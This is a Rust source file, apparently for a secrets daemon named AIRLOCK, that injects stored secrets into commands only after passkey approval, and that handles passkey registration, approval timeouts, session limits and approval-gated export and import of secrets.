use std::collections::HashMap;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};

use airlock_core::{
    prf_eval_salt, public_matches_kind, AddWrapChallengeData, AddWrapSubmit, AirlockError,
    ClientRequest, DaemonResponse, MigrateChallengeData, MigrateSubmit, RecoverChallengeData,
    RecoverItem, RecoverSubmit, SealChallengeData, SealSubmit, SecretType, SessionStatus,
    UnsealChallengeData, UnsealItem, UnsealSubmit, Vault, GENERATE_KINDS,
};
use anyhow::{anyhow, Context, Result};
use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine as _};
use log::{debug, info, warn};
use nix::sys::signal::{self, Signal};
use nix::sys::socket::{recvmsg, ControlMessageOwned, MsgFlags, SockaddrStorage};
use nix::unistd::{Gid, Pid, Uid};
use std::io::IoSliceMut;
use std::os::unix::io::AsRawFd;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::unix::{OwnedReadHalf, OwnedWriteHalf};
use tokio::net::{UnixListener, UnixStream};
use tokio::signal as tokio_signal;
#[cfg(unix)]
use tokio::signal::unix::{self, SignalKind};
use tokio::sync::mpsc::{self, Sender};
use tokio::sync::{broadcast, Mutex, Notify};
use uuid::Uuid;
use webauthn_rs::prelude::{PasskeyAuthentication, PasskeyRegistration};
use zeroize::{Zeroize, Zeroizing};

use crate::passkey::{augment_options_request_prf, augment_options_with_prf_eval, PasskeyManager};
use crate::process::{ClientStdio, ProcessLauncher};
use crate::secret_store::SecretStore;

const HEADER_LEN: usize = 4;

/// How long a queued `run` waits for human approval before failing cleanly.
/// Prevents an agent (cron / autonomous) from hanging forever if nobody clicks.
const APPROVAL_TIMEOUT: Duration = Duration::from_secs(600);

pub(crate) struct PasskeyRegistrationSession {
    alias: String,
    state: PasskeyRegistration,
}

/// Adding another passkey waits for an assertion (UV) with one already registered.
/// Without it an agent running as the same uid could register its own passkey (audit C1).
pub(crate) struct PendingRegistrationAuth {
    alias: String,
    prf: bool,
    state: PasskeyAuthentication,
    created: Instant,
}

/// How long the challenge confirming a new passkey registration stays valid.
const REGISTRATION_AUTH_TTL: Duration = Duration::from_secs(300);

/// Rodzaj powiadomienia (push) o dodaniu passkeya — patrz `DaemonState::notices_tx`.
pub(crate) const NOTICE_PASSKEY_REGISTERED: &str = "passkey_registered";

pub(crate) struct PasskeyAuthenticationSession {
    request_id: u64,
    state: PasskeyAuthentication,
    ttl: Option<Duration>,
}

pub(crate) struct PendingRequest {
    alias: String,
    uid: u32,
    notify: Arc<Notify>,
    command: String,
    /// Exact argv of a `run` request. Only these approvals may open a cached
    /// session, and the session is bound to this argv: `--for` never extends to
    /// a different command, nor to export/import/generate approvals.
    argv: Option<Vec<String>>,
    /// `admin generate`: `(key, kind)` — approval = seal with a value
    /// generated in the browser, not Tier A / unseal.
    generate: Option<(String, String)>,
}

pub(crate) struct PendingSeal {
    alias: String,
    key: String,
    secret_type: String,
    state: PasskeyAuthentication,
    /// Kind of generated secret (`None` = value typed by hand).
    generate: Option<String>,
    /// The `request_generate` request waiting for the result of this seal.
    request_id: Option<u64>,
}

pub(crate) struct PendingUnseal {
    request_id: u64,
    notify: Arc<Notify>,
    state: PasskeyAuthentication,
    receiver: crate::sealed::SealedBoxReceiver,
}

pub(crate) struct PendingAddWrap {
    alias: String,
    state1: PasskeyAuthentication,
    state2: PasskeyAuthentication,
}

/// A cached approval: `(alias, peer uid, exact argv)`.
pub type SessionKey = (String, u32, Vec<String>);

pub struct DaemonState {
    pub vault: Vault,
    pub master_password: Zeroizing<String>,
    pub target_user: String,
    pub target_uid: Uid,
    pub target_gid: Gid,
    pub running: HashMap<u64, i32>,
    pub(crate) pending: HashMap<u64, PendingRequest>,
    pub sessions: HashMap<SessionKey, Instant>,
    pub next_request_id: u64,
    pub(crate) passkey_registrations: HashMap<String, PasskeyRegistrationSession>,
    pub(crate) pending_registration_auth: HashMap<String, PendingRegistrationAuth>,
    pub(crate) passkey_authentications: HashMap<String, PasskeyAuthenticationSession>,
    pub(crate) pending_seals: HashMap<String, PendingSeal>,
    pub(crate) pending_unseals: HashMap<String, PendingUnseal>,
    pub(crate) pending_add_wraps: HashMap<String, PendingAddWrap>,
    pub(crate) unsealed: HashMap<u64, HashMap<String, String>>,
    /// Public part of generated secrets, picked up by waiting `request_generate` calls.
    pub(crate) generated: HashMap<u64, String>,
    /// Broadcast of `(request_id, alias, command)` when a request needs approval.
    /// Consumed by `subscribe_events` clients (the persistent approval bridge).
    pub(crate) events_tx: broadcast::Sender<(u64, String, String)>,
    /// In-flight passkey login challenges (bridge `login_challenge` → `login_verify`).
    pub(crate) login_sessions: HashMap<String, PasskeyAuthentication>,
    /// Security events (e.g. a passkey added) for `subscribe_events` → push.
    pub(crate) notices_tx: broadcast::Sender<String>,
}

impl DaemonState {
    pub fn new(
        vault: Vault,
        master_password: String,
        target_user: String,
        target_uid: Uid,
        target_gid: Gid,
    ) -> Self {
        Self {
            vault,
            master_password: Zeroizing::new(master_password),
            target_user,
            target_uid,
            target_gid,
            running: HashMap::new(),
            pending: HashMap::new(),
            sessions: HashMap::new(),
            next_request_id: 1,
            passkey_registrations: HashMap::new(),
            pending_registration_auth: HashMap::new(),
            passkey_authentications: HashMap::new(),
            pending_seals: HashMap::new(),
            pending_unseals: HashMap::new(),
            pending_add_wraps: HashMap::new(),
            unsealed: HashMap::new(),
            generated: HashMap::new(),
            events_tx: broadcast::channel(64).0,
            login_sessions: HashMap::new(),
            notices_tx: broadcast::channel(16).0,
        }
    }
}

pub struct AirlockServer {
    socket_path: PathBuf,
    state: Arc<Mutex<DaemonState>>,
    passkey: Option<Arc<PasskeyManager>>,
}

impl AirlockServer {
    pub fn new<P: Into<PathBuf>>(
        socket_path: P,
        state: Arc<Mutex<DaemonState>>,
        passkey: Option<Arc<PasskeyManager>>,
    ) -> Self {
        Self {
            socket_path: socket_path.into(),
            state,
            passkey,
        }
    }

    pub async fn run(&self) -> Result<()> {
        if Path::new(&self.socket_path).exists() {
            fs::remove_file(&self.socket_path).with_context(|| {
                format!(
                    "failed to remove existing socket {}",
                    self.socket_path.display()
                )
            })?;
        }

        let listener = UnixListener::bind(&self.socket_path)
            .with_context(|| format!("failed to bind socket {}", self.socket_path.display()))?;
        fs::set_permissions(&self.socket_path, fs::Permissions::from_mode(0o770))?;

        let shutdown = shutdown_signal();
        tokio::pin!(shutdown);

        loop {
            tokio::select! {
                res = listener.accept() => {
                    let (stream, _) = res?;
                    let state = self.state.clone();
                    let passkey = self.passkey.clone();
                    tokio::spawn(async move {
                        if let Err(err) = handle_client(stream, state, passkey).await {
                            warn!("client error: {err}");
                        }
                    });
                }
                _ = &mut shutdown => {
                    info!("shutdown signal received");
                    break;
                }
            }
        }

        if Path::new(&self.socket_path).exists() {
            fs::remove_file(&self.socket_path).with_context(|| {
                format!("failed to remove socket {}", self.socket_path.display())
            })?;
        }
        info!("daemon stopped; master key cleared on drop");
        Ok(())
    }
}

pub async fn handle_client(
    stream: UnixStream,
    state: Arc<Mutex<DaemonState>>,
    passkey: Option<Arc<PasskeyManager>>,
) -> Result<()> {
    let peer = match stream.peer_cred() {
        Ok(peer) => peer,
        Err(err) => {
            warn!("unable to obtain peer credentials: {err}");
            return Ok(());
        }
    };
    let std_stream = stream.into_std()?;
    let (std_stream, client_stdio) = receive_client_stdio(std_stream)?;
    let stream = UnixStream::from_std(std_stream)?;
    let (mut reader, writer) = stream.into_split();
    let (response_tx, mut response_rx) = mpsc::channel::<DaemonResponse>(64);
    tokio::spawn(async move {
        let mut writer = writer;
        while let Some(response) = response_rx.recv().await {
            if let Err(err) = send_response(&mut writer, &response).await {
                warn!("failed to send response: {err}");
                break;
            }
        }
    });

    loop {
        let request = match read_request(&mut reader).await {
            Ok(Some(req)) => req,
            Ok(None) => return Ok(()),
            Err(err) => {
                warn!("request decode error: {err}");
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 400,
                        msg: err.to_string(),
                    })
                    .await;
                continue;
            }
        };

        match &request {
            ClientRequest::Run { alias, args } => {
                info!(
                    "request: run alias='{}' args={} uid={}",
                    alias,
                    args.len(),
                    peer.uid()
                );
            }
            ClientRequest::AdminAction { command, .. } => {
                info!("request: admin command='{}' uid={}", command, peer.uid());
            }
        }

        if let ClientRequest::Run { .. } = &request {
            let allowed_uid = {
                let guard = state.lock().await;
                guard.target_uid.as_raw()
            };
            if peer.uid() != 0 && peer.uid() != allowed_uid {
                warn!("run request rejected for uid {}", peer.uid());
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 403,
                        msg: "uid not authorized".into(),
                    })
                    .await;
                continue;
            }
        }

        match request {
            ClientRequest::Run { alias, args } => {
                if client_stdio.is_none() {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 400,
                            msg: "missing client stdio descriptors".into(),
                        })
                        .await;
                    continue;
                }
                if args.is_empty() {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 422,
                            msg: "missing executable argument".into(),
                        })
                        .await;
                    continue;
                }

                let executable = args[0].clone();
                let child_args = args[1..].to_vec();
                let cmd_str = args.join(" ");

                let uid = peer.uid();
                let (req_id, needs_approval, notify) = {
                    let mut guard = state.lock().await;
                    purge_expired_sessions(&mut guard.sessions);
                    let id = guard.next_request_id;
                    guard.next_request_id += 1;
                    // PRF secrets always require Touch ID — never use session cache.
                    let is_prf = guard.vault.has_prf_secrets(&alias).unwrap_or(false);
                    let session_key: SessionKey = (alias.clone(), uid, args.clone());
                    let session_valid =
                        !is_prf && session_is_valid(&guard.sessions, &session_key, Instant::now());
                    if session_valid {
                        (id, false, None)
                    } else {
                        if !session_valid {
                            guard.sessions.remove(&session_key);
                        }
                        let notify = Arc::new(Notify::new());
                        guard.pending.insert(
                            id,
                            PendingRequest {
                                alias: alias.clone(),
                                uid,
                                notify: notify.clone(),
                                command: cmd_str.clone(),
                                argv: Some(args.clone()),
                                generate: None,
                            },
                        );
                        // Notify any subscribed approval bridge (ignore if no listeners).
                        let _ = guard.events_tx.send((id, alias.clone(), cmd_str.clone()));
                        (id, true, Some(notify))
                    }
                };
                if needs_approval {
                    info!(
                        "queued request #{req_id}: alias='{}' executable='{}'",
                        alias, executable
                    );
                } else {
                    info!(
                        "session valid; executing request #{req_id}: alias='{}' executable='{}'",
                        alias, executable
                    );
                }
                let _ = response_tx
                    .send(DaemonResponse::Pending {
                        request_id: req_id,
                        needs_approval,
                    })
                    .await;
                if let Some(notify) = notify {
                    // Don't block the agent forever: if no one approves on the listener
                    // within the window, drop the pending request and return a clean error
                    // instead of hanging the `run` call indefinitely.
                    if tokio::time::timeout(APPROVAL_TIMEOUT, notify.notified())
                        .await
                        .is_err()
                    {
                        state.lock().await.pending.remove(&req_id);
                        warn!(
                            "request #{req_id} timed out awaiting approval ({}s)",
                            APPROVAL_TIMEOUT.as_secs()
                        );
                        let _ = response_tx
                            .send(DaemonResponse::Error {
                                code: 408,
                                msg: format!(
                                    "approval timed out after {}s — no one approved on the listener",
                                    APPROVAL_TIMEOUT.as_secs()
                                ),
                            })
                            .await;
                        continue;
                    }
                }
                match fetch_and_spawn(
                    alias,
                    executable,
                    child_args,
                    req_id,
                    client_stdio.as_ref(),
                    state.clone(),
                )
                .await
                {
                    Ok(message) => {
                        let _ = response_tx.send(DaemonResponse::Ok { message }).await;
                    }
                    Err(err) => {
                        if let Some(domain) = err.downcast_ref::<AirlockError>() {
                            if matches!(domain, AirlockError::SecretNotFound(_)) {
                                warn!("alias not found for uid {}: {}", peer.uid(), domain);
                            } else {
                                warn!("domain error: {domain}");
                            }
                            let (code, msg) = map_airlock_error(domain);
                            let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                        } else {
                            warn!("spawn error: {err}");
                            let _ = response_tx
                                .send(DaemonResponse::Error {
                                    code: 500,
                                    msg: err.to_string(),
                                })
                                .await;
                        }
                    }
                }
            }
            ClientRequest::AdminAction { command, payload } => {
                if let Err(err) = handle_admin_action(
                    command,
                    payload,
                    state.clone(),
                    passkey.clone(),
                    response_tx.clone(),
                    peer.uid(),
                )
                .await
                {
                    warn!("admin action error: {err}");
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 500,
                            msg: err.to_string(),
                        })
                        .await;
                }
            }
        }
    }
}

async fn fetch_and_spawn(
    alias: String,
    executable: String,
    args: Vec<String>,
    request_id: u64,
    client_stdio: Option<&ClientStdio>,
    state: Arc<Mutex<DaemonState>>,
) -> Result<String> {
    // PRF path: unsealed secrets were stored by submit_unseal.
    let prf_secrets = {
        let mut guard = state.lock().await;
        guard.unsealed.remove(&request_id)
    };

    let (secrets, target_user) = if let Some(prf_map) = prf_secrets {
        let target_user = state.lock().await.target_user.clone();
        (prf_map, target_user)
    } else {
        let guard = state.lock().await;
        let store = SecretStore::new(&guard.vault, guard.master_password.as_str());
        let secrets = store
            .get_decrypted_secrets(&alias)
            .map_err(|err| anyhow!(err))?;
        (secrets, guard.target_user.clone())
    };

    let clear_env = std::env::var("AIRLOCK_ENV_CLEAR")
        .map(|val| val == "1" || val.eq_ignore_ascii_case("true"))
        .unwrap_or(false);
    let launcher = ProcessLauncher::new(clear_env);
    // spawn_with_secrets takes ownership and zeros String values before dropping.
    let mut child = launcher
        .spawn_with_secrets(executable.clone(), args, secrets, target_user, client_stdio)
        .await?;
    if let Some(pid) = child.id() {
        state.lock().await.running.insert(request_id, pid as i32);
    }
    let status = child.wait().await?;
    state.lock().await.running.remove(&request_id);
    Ok(format!("process exited ({status}) for {executable}"))
}

// ---------- export / import (the .airlock-export file is encrypted by the CLI) ----------

/// Queues a passkey approval (same path as `run`: tab/notification in the bridge,
/// Tier A = authenticate, Tier C alias = unseal) and waits. Returns `None` on timeout
/// (the error has already been sent to the client).
async fn await_approval(
    state: &Arc<Mutex<DaemonState>>,
    response_tx: &Sender<DaemonResponse>,
    alias: String,
    command: String,
    uid: u32,
) -> Result<Option<u64>> {
    let notify = Arc::new(Notify::new());
    let req_id = {
        let mut guard = state.lock().await;
        let id = guard.next_request_id;
        guard.next_request_id += 1;
        guard.pending.insert(
            id,
            PendingRequest {
                alias: alias.clone(),
                uid,
                notify: notify.clone(),
                command: command.clone(),
                argv: None,
                generate: None,
            },
        );
        let _ = guard.events_tx.send((id, alias.clone(), command));
        id
    };
    info!("queued approval #{req_id} for '{alias}'");
    let _ = response_tx
        .send(DaemonResponse::Pending {
            request_id: req_id,
            needs_approval: true,
        })
        .await;
    if tokio::time::timeout(APPROVAL_TIMEOUT, notify.notified())
        .await
        .is_err()
    {
        let mut guard = state.lock().await;
        guard.pending.remove(&req_id);
        guard.unsealed.remove(&req_id);
        drop(guard);
        warn!("approval #{req_id} timed out");
        let _ = response_tx
            .send(DaemonResponse::Error {
                code: 408,
                msg: format!(
                    "no approval for #{req_id} within {}s",
                    APPROVAL_TIMEOUT.as_secs()
                ),
            })
            .await;
        return Ok(None);
    }
    Ok(Some(req_id))
}

async fn reject_foreign_uid(
    state: &Arc<Mutex<DaemonState>>,
    response_tx: &Sender<DaemonResponse>,
    uid: u32,
) -> bool {
    let allowed = state.lock().await.target_uid.as_raw();
    if uid != 0 && uid != allowed {
        warn!("admin action rejected for uid {uid}");
        let _ = response_tx
            .send(DaemonResponse::Error {
                code: 403,
                msg: "uid not authorized".into(),
            })
            .await;
        return true;
    }
    false
}

/// `register_passkey` {"alias", "prf"}.
/// The first passkey (empty vault) registers immediately — that is the owner bootstrap.
/// Every later one first needs an assertion (UV) with an existing passkey: the daemon
/// replies with a `Challenge` in `register-auth` mode, and the registration challenge is
/// issued only by `authorize_passkey_registration` after successful verification.
async fn handle_register_passkey(
    payload: Vec<u8>,
    state: Arc<Mutex<DaemonState>>,
    manager: &PasskeyManager,
    response_tx: Sender<DaemonResponse>,
    uid: u32,
) -> Result<()> {
    if reject_foreign_uid(&state, &response_tx, uid).await {
        return Ok(());
    }
    let req: serde_json::Value = serde_json::from_slice(&payload)
        .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
    let alias = req
        .get("alias")
        .and_then(|v| v.as_str())
        .ok_or_else(|| anyhow!("missing alias field"))?
        .to_string();
    let request_prf = req.get("prf").and_then(|v| v.as_bool()).unwrap_or(false);
    let existing = state
        .lock()
        .await
        .vault
        .list_authenticators()
        .map_err(|e| anyhow!(e))?;
    if existing.is_empty() {
        info!("first passkey registration for alias '{alias}' prf={request_prf}");
        return send_registration_challenge(&state, manager, &response_tx, alias, request_prf)
            .await;
    }
    info!(
        "passkey registration for alias '{alias}' prf={request_prf} — requires an existing passkey"
    );
    // When no stored record is a readable passkey, start_authentication fails —
    // registration is then blocked, not open.
    let (challenge, auth_state) = match manager.start_authentication(&existing) {
        Ok(v) => v,
        Err(e) => {
            warn!("cannot build registration authorization challenge: {e}");
            let _ = response_tx
                .send(DaemonResponse::Error {
                    code: 500,
                    msg: "cannot verify an existing passkey; registration refused".into(),
                })
                .await;
            return Ok(());
        }
    };
    let token = Uuid::new_v4().to_string();
    {
        let mut guard = state.lock().await;
        guard
            .pending_registration_auth
            .retain(|_, p| p.created.elapsed() < REGISTRATION_AUTH_TTL);
        guard.pending_registration_auth.insert(
            token.clone(),
            PendingRegistrationAuth {
                alias: alias.clone(),
                prf: request_prf,
                state: auth_state,
                created: Instant::now(),
            },
        );
    }
    let options = serde_json::to_string(&challenge)?;
    let data = serde_json::json!({ "alias": alias }).to_string();
    let _ = response_tx
        .send(DaemonResponse::Challenge {
            label: "Confirm adding a new AIRLOCK passkey with an existing one".into(),
            token,
            options,
            mode: "register-auth".into(),
            data: Some(data),
        })
        .await;
    Ok(())
}

/// `authorize_passkey_registration` {"token", "assertion"}: verifies the assertion made
/// with an existing passkey and only then issues the registration challenge. The token is
/// single-use — a failed attempt consumes it too.
async fn handle_authorize_passkey_registration(
    payload: Vec<u8>,
    state: Arc<Mutex<DaemonState>>,
    manager: &PasskeyManager,
    response_tx: Sender<DaemonResponse>,
    uid: u32,
) -> Result<()> {
    if reject_foreign_uid(&state, &response_tx, uid).await {
        return Ok(());
    }
    let req: serde_json::Value = serde_json::from_slice(&payload)
        .map_err(|_| anyhow!("payload must include token and assertion"))?;
    let token = req
        .get("token")
        .and_then(|v| v.as_str())
        .ok_or_else(|| anyhow!("missing token field"))?;
    let assertion = req
        .get("assertion")
        .and_then(|v| v.as_str())
        .ok_or_else(|| anyhow!("missing assertion field"))?;
    let pending = state.lock().await.pending_registration_auth.remove(token);
    let Some(pending) = pending.filter(|p| p.created.elapsed() < REGISTRATION_AUTH_TTL) else {
        let _ = response_tx
            .send(DaemonResponse::Error {
                code: 404,
                msg: "registration authorization not found or expired".into(),
            })
            .await;
        return Ok(());
    };
    if let Err(e) = manager.finish_authentication(assertion, &pending.state) {
        warn!(
            "passkey registration for alias '{}' refused: existing passkey not verified: {e}",
            pending.alias
        );
        let _ = response_tx
            .send(DaemonResponse::Error {
                code: 401,
                msg: format!("existing passkey not verified: {e}"),
            })
            .await;
        return Ok(());
    }
    info!(
        "existing passkey verified — issuing registration challenge for alias '{}'",
        pending.alias
    );
    send_registration_challenge(&state, manager, &response_tx, pending.alias, pending.prf).await
}

async fn send_registration_challenge(
    state: &Arc<Mutex<DaemonState>>,
    manager: &PasskeyManager,
    response_tx: &Sender<DaemonResponse>,
    alias: String,
    request_prf: bool,
) -> Result<()> {
    let (challenge, reg_state) = manager.start_registration(&alias, &alias)?;
    let token = Uuid::new_v4().to_string();
    state.lock().await.passkey_registrations.insert(
        token.clone(),
        PasskeyRegistrationSession {
            alias,
            state: reg_state,
        },
    );
    let raw_options = serde_json::to_string(&challenge)?;
    let options = if request_prf {
        augment_options_request_prf(&raw_options).unwrap_or(raw_options)
    } else {
        raw_options
    };
    let mode = if request_prf {
        "register-prf"
    } else {
        "register"
    };
    let _ = response_tx
        .send(DaemonResponse::Challenge {
            label: "Register AIRLOCK passkey".into(),
            token,
            options,
            mode: mode.into(),
            data: None,
        })
        .await;
    Ok(())
}

/// `export_secrets` {"aliases": [..]} (empty list = whole vault).
/// One passkey approval for all Tier A aliases + a separate unseal (Touch ID) for each
/// Tier C alias. Response: `Output` with JSON {secrets, skipped} — only the CLI encrypts.
async fn handle_export_secrets(
    payload: Vec<u8>,
    state: Arc<Mutex<DaemonState>>,
    response_tx: Sender<DaemonResponse>,
    uid: u32,
) -> Result<()> {
    if reject_foreign_uid(&state, &response_tx, uid).await {
        return Ok(());
    }
    let req: serde_json::Value =
        serde_json::from_slice(&payload).map_err(|_| anyhow!("payload must be JSON"))?;
    let requested: Vec<String> = req
        .get("aliases")
        .and_then(|v| v.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|x| x.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();

    // Classify before any approval — an unknown alias is an immediate error.
    let mut master = Vec::new();
    let mut prf = Vec::new();
    let mut skipped = Vec::new();
    {
        let guard = state.lock().await;
        let all: Vec<String> = guard
            .vault
            .list_secrets()
            .map_err(|e| anyhow!(e))?
            .into_iter()
            .map(|m| m.alias)
            .collect();
        let wanted = if requested.is_empty() {
            all.clone()
        } else {
            requested
        };
        let mut seen = std::collections::HashSet::new();
        for alias in wanted {
            if !seen.insert(alias.clone()) {
                continue;
            }
            if !all.contains(&alias) {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: format!("alias '{alias}' does not exist — nothing exported"),
                    })
                    .await;
                return Ok(());
            }
            let is_prf = guard
                .vault
                .has_prf_secrets(&alias)
                .map_err(|e| anyhow!(e))?;
            let is_master = guard
                .vault
                .has_master_secrets(&alias)
                .map_err(|e| anyhow!(e))?;
            let has_refs = guard.vault.has_op_refs(&alias).unwrap_or(false)
                || guard.vault.has_op_secrets(&alias).unwrap_or(false)
                || guard.vault.has_keychain_refs(&alias).unwrap_or(false);
            if is_prf {
                prf.push(alias);
            } else if is_master {
                if has_refs {
                    skipped.push(serde_json::json!({"alias": alias.clone(),
                        "reason": "partial: 1Password/Keychain references skipped"}));
                }
                master.push(alias);
            } else {
                skipped.push(serde_json::json!({"alias": alias,
                    "reason": "only a 1Password/Keychain reference — no value in the vault"}));
            }
        }
    }
    info!(
        "export requested by uid {uid}: {} Tier A, {} Tier C, {} skipped",
        master.len(),
        prf.len(),
        skipped.len()
    );

    let mut secrets: Vec<serde_json::Value> = Vec::new();

    if !master.is_empty() {
        let label = format!("⟨EXPORT⟩ {} Tier A secrets", master.len());
        let cmd = format!("airlock admin export → file: {}", master.join(", "));
        if await_approval(&state, &response_tx, label, cmd, uid)
            .await?
            .is_none()
        {
            return Ok(());
        }
        let guard = state.lock().await;
        for alias in &master {
            let items = guard
                .vault
                .get_secrets(alias, guard.master_password.as_str())
                .map_err(|e| anyhow!(e))?;
            let entries: Vec<serde_json::Value> = items
                .iter()
                .map(|d| {
                    serde_json::json!({"key": d.key, "type": d.secret_type.to_string(),
                        "value": d.content})
                })
                .collect();
            secrets.push(serde_json::json!({"alias": alias, "protection": "master",
                "entries": entries}));
        }
    }

    for alias in &prf {
        let cmd = "airlock admin export → file (Tier C, requires Touch ID)".to_string();
        let Some(req_id) = await_approval(&state, &response_tx, alias.clone(), cmd, uid).await?
        else {
            return Ok(());
        };
        let (map, rows) = {
            let mut guard = state.lock().await;
            let map = guard.unsealed.remove(&req_id);
            let rows = guard.vault.get_prf_secrets(alias).map_err(|e| anyhow!(e))?;
            (map, rows)
        };
        let Some(mut map) = map else {
            let _ = response_tx
                .send(DaemonResponse::Error {
                    code: 500,
                    msg: format!("'{alias}': approved without unseal — aborted"),
                })
                .await;
            return Ok(());
        };
        let mut entries = Vec::new();
        for row in &rows {
            if let Some(mut v) = map.remove(&row.key) {
                entries.push(serde_json::json!({"key": row.key,
                    "type": row.secret_type.to_string(), "value": v}));
                v.zeroize();
            }
        }
        for (_, mut v) in map.drain() {
            v.zeroize();
        }
        if entries.len() != rows.len() {
            let _ = response_tx
                .send(DaemonResponse::Error {
                    code: 500,
                    msg: format!(
                        "'{alias}': unsealed {} of {} entries — aborted",
                        entries.len(),
                        rows.len()
                    ),
                })
                .await;
            return Ok(());
        }
        secrets.push(serde_json::json!({"alias": alias, "protection": "prf",
            "entries": entries}));
    }

    let data =
        Zeroizing::new(serde_json::json!({"secrets": secrets, "skipped": skipped}).to_string());
    // serde_json::Value does not zeroize itself — overwrite the values before dropping.
    for s in secrets.iter_mut() {
        if let Some(es) = s.get_mut("entries").and_then(|e| e.as_array_mut()) {
            for e in es {
                if let Some(serde_json::Value::String(v)) = e.get_mut("value") {
                    v.zeroize();
                }
            }
        }
    }
    info!("export: issued {} aliases to uid {uid}", secrets.len());
    let _ = response_tx
        .send(DaemonResponse::Output {
            data: data.to_string(),
        })
        .await;
    let _ = response_tx
        .send(DaemonResponse::Ok {
            message: "export ready".into(),
        })
        .await;
    Ok(())
}

/// `import_secrets` {"secrets": [ExportSecret..], "overwrite": bool}.
/// One passkey approval; everything is stored as Tier A (the daemon master).
/// `Output` response: {"imported": [..], "skipped": [..], "was_prf": [..]}.
async fn handle_import_secrets(
    payload: Vec<u8>,
    state: Arc<Mutex<DaemonState>>,
    response_tx: Sender<DaemonResponse>,
    uid: u32,
) -> Result<()> {
    if reject_foreign_uid(&state, &response_tx, uid).await {
        return Ok(());
    }
    struct ImportReq {
        secrets: Vec<airlock_core::export::ExportSecret>,
        overwrite: bool,
    }
    let payload = Zeroizing::new(payload);
    let req = {
        let mut v: serde_json::Value =
            serde_json::from_slice(&payload).map_err(|e| anyhow!("payload import_secrets: {e}"))?;
        let overwrite = v
            .get("overwrite")
            .and_then(|x| x.as_bool())
            .unwrap_or(false);
        let secrets = serde_json::from_value(
            v.get_mut("secrets")
                .map(serde_json::Value::take)
                .unwrap_or_default(),
        )
        .map_err(|e| anyhow!("payload import_secrets.secrets: {e}"))?;
        ImportReq { secrets, overwrite }
    };
    // Same validation as when reading the file.
    airlock_core::export::ExportBundle {
        format: airlock_core::export::BUNDLE_FORMAT.into(),
        version: airlock_core::export::BUNDLE_VERSION,
        created_at: String::new(),
        source_host: String::new(),
        secrets: req.secrets.clone(),
        skipped: vec![],
    }
    .validate()
    .map_err(|e| anyhow!(e))?;

    let existing: Vec<String> = {
        let guard = state.lock().await;
        guard
            .vault
            .list_secrets()
            .map_err(|e| anyhow!(e))?
            .into_iter()
            .map(|m| m.alias)
            .collect()
    };
    let mut todo = Vec::new();
    let mut skipped = Vec::new();
    for s in &req.secrets {
        if existing.contains(&s.alias) && !req.overwrite {
            skipped.push(s.alias.clone());
        } else {
            todo.push(s);
        }
    }
    if todo.is_empty() {
        let _ = response_tx
            .send(DaemonResponse::Output {
                data: serde_json::json!({"imported": [], "skipped": skipped, "was_prf": []})
                    .to_string(),
            })
            .await;
        let _ = response_tx
            .send(DaemonResponse::Ok {
                message: "nothing to import".into(),
            })
            .await;
        return Ok(());
    }

    let names: Vec<&str> = todo.iter().map(|s| s.alias.as_str()).collect();
    let label = format!("⟨IMPORT⟩ {} secrets", todo.len());
    let cmd = format!(
        "airlock admin import{}: {}",
        if req.overwrite { " --overwrite" } else { "" },
        names.join(", ")
    );
    if await_approval(&state, &response_tx, label, cmd, uid)
        .await?
        .is_none()
    {
        return Ok(());
    }

    let mut imported = Vec::new();
    let mut was_prf = Vec::new();
    let guard = state.lock().await;
    for s in todo {
        if existing.contains(&s.alias) {
            match guard.vault.remove_secret(&s.alias) {
                Ok(()) | Err(AirlockError::SecretNotFound(_)) => {}
                Err(e) => return Err(anyhow!(e)),
            }
        }
        for e in &s.entries {
            let t: SecretType = e.secret_type.parse().map_err(|err: String| anyhow!(err))?;
            guard
                .vault
                .import_entry(
                    &s.alias,
                    &e.key,
                    t,
                    &e.value,
                    guard.master_password.as_str(),
                    uid,
                )
                .map_err(|err| anyhow!(err))
                .with_context(|| format!("import '{}' / '{}'", s.alias, e.key))?;
        }
        if s.protection == "prf" {
            was_prf.push(s.alias.clone());
        }
        imported.push(s.alias.clone());
    }
    drop(guard);
    info!("import by uid {uid}: {} aliases", imported.len());
    let _ = response_tx
        .send(DaemonResponse::Output {
            data: serde_json::json!({"imported": imported, "skipped": skipped,
                "was_prf": was_prf})
            .to_string(),
        })
        .await;
    let _ = response_tx
        .send(DaemonResponse::Ok {
            message: "import done".into(),
        })
        .await;
    Ok(())
}

/// Longest approval session the daemon accepts when no override is set.
const DEFAULT_MAX_SESSION: Duration = Duration::from_secs(8 * 60 * 60);

/// Maximum `--for` window: `AIRLOCK_MAX_SESSION_SECS` if set and valid, else 8 h.
/// `0` disables cached sessions entirely (every request needs a passkey).
fn max_session_length() -> Duration {
    match std::env::var("AIRLOCK_MAX_SESSION_SECS") {
        Ok(raw) => match raw.trim().parse::<u64>() {
            Ok(secs) => Duration::from_secs(secs),
            Err(_) => {
                warn!("ignoring invalid AIRLOCK_MAX_SESSION_SECS={raw:?}, using 8h");
                DEFAULT_MAX_SESSION
            }
        },
        Err(_) => DEFAULT_MAX_SESSION,
    }
}

/// Validates a requested session length against the maximum. A zero request means
/// "no session". Over-long requests are rejected, not clamped, so the approver
/// never gets a shorter window than they think they asked for without knowing.
fn check_session_ttl(
    requested: Option<Duration>,
    max: Duration,
) -> std::result::Result<Option<Duration>, String> {
    match requested {
        None => Ok(None),
        Some(ttl) if ttl.is_zero() => Ok(None),
        Some(_) if max.is_zero() => {
            Err("approval sessions are disabled on this daemon (AIRLOCK_MAX_SESSION_SECS=0); approve without --for".into())
        }
        Some(ttl) if ttl > max => Err(format!(
            "--for {}s exceeds the maximum session length of {}s (set AIRLOCK_MAX_SESSION_SECS on the daemon to change it)",
            ttl.as_secs(),
            max.as_secs()
        )),
        Some(ttl) => Ok(Some(ttl)),
    }
}

